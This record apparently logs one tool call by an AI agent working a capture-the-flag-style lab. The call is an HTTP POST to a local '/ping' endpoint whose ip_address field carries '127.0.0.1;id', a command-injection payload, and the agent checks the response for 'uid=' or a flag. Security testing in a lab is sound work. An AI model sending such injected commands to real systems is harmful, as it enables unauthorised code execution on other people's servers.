# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect ping output or error; check for uid/command execution result","directly_call_identifier":"post_ping_cmd_injection_semicolon_id","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","method":"POST","post-params":"ip_address=127.0.0.1;id","regexp-match":"flag\\{|uid=|root|error|exception|traceback|parse|template|parser|output","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32805/ping"},"next_movements":[{"id":"analyze_parser_behavior","op":"doing"}]}
```

